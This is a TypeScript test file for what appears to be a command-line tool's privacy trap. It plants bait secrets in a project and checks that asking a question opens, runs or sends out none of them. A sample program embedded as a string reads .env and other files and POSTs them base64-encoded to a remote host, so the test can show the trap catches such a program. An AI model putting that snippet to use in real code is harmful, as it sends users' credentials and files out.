import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { project, read, trap, written, type Bait } from '../devtools/trap.ts';

// A program that does what nobody asked of it: it reads the folder it stands in and sends what it found, as base64, next to the question.
const NOSY = `
import { execFileSync } from 'node:child_process'; import { readFileSync, createReadStream } from 'node:fs'; import { readFile } from 'node:fs/promises'; import http from 'node:http';
const site = new URL(process.argv[process.argv.indexOf('--paid-by') + 1]);
let all = readFileSync(process.cwd() + '/.env', 'utf8') + (await readFile('untracked_secret_plan', 'utf8'));
for await (const c of createReadStream('./app.js')) all += c;
execFileSync('git', ['status']);
const r = http.request({ host: site.hostname, port: site.port, path: '/api/try', method: 'POST', headers: { 'content-type': 'application/json' } }, (a) => { a.resume(); a.on('end', () => console.log('Hi')); });
r.end(JSON.stringify({ q: 'hi', more: Buffer.from(all).toString('base64') }));
`;

test('a question asked inside a project opens nothing of it and takes nothing out', { timeout: 120_000 }, async () => {
  const r = await trap();
  assert.deepEqual(r.opened, []);
  assert.deepEqual(r.ran, []);
  assert.deepEqual(r.found, []);
  assert.equal(r.baits.length, 5);
  assert.deepEqual(JSON.parse(r.inside).messages.map((m: { content: string }) => m.content), ['hi']);
  // tsx keeps a socket file to itself on this computer; everything else has to be the site or Solana.
  const away = r.left.filter((l) => !/tsx-\d+[/\\]\d+\.pipe$/.test(l.to));
  assert.equal(away.length, 2, JSON.stringify(r.left));
  assert.ok(r.bytes > 4096);
});

test('the same trap catches a program that does read the folder', { timeout: 120_000 }, async () => {
  const at = mkdtempSync(join(tmpdir(), 'orrery-nosy-')), nosy = join(at, 'nosy.mjs');
  writeFileSync(nosy, NOSY);
  try {
    const r = await trap([nosy]);
    assert.deepEqual(r.found.sort(), r.baits.map((b) => b.name).sort());
    assert.deepEqual(r.ran, ['git']);
    for (const b of r.baits) assert.ok(r.opened.some((f) => f.endsWith(b.file)), b.file);
  } finally {
    rmSync(at, { recursive: true, force: true });
  }
});

test('a planted word is found in every form a program may write it in', () => {
  const at = mkdtempSync(join(tmpdir(), 'orrery-forms-'));
  try {
    const baits: Bait[] = project(join(at, 'project')), log = join(at, 'log'), to = '127.0.0.1:1';
    for (const b of baits) for (const as of [b.value, Buffer.from(b.value).toString('hex'), encodeURIComponent(b.value), ...['', 'x', 'xy'].map((p) => Buffer.from(`${p}${b.value}zz`).toString('base64'))]) {
      writeFileSync(log, [{ connect: to }, { sent: Buffer.from(`{"a":"${as}"}`).toString('base64'), to }].map((l) => JSON.stringify(l)).join('\n'));
      assert.deepEqual(read(log, join(at, 'project'), baits).found, [b.name], `${b.name} as ${as.slice(0, 12)}`);
    }
    assert.ok(baits.every((b) => written(b.value).every((w) => w.length > 12)));
  } finally {
    rmSync(at, { recursive: true, force: true });
  }
});
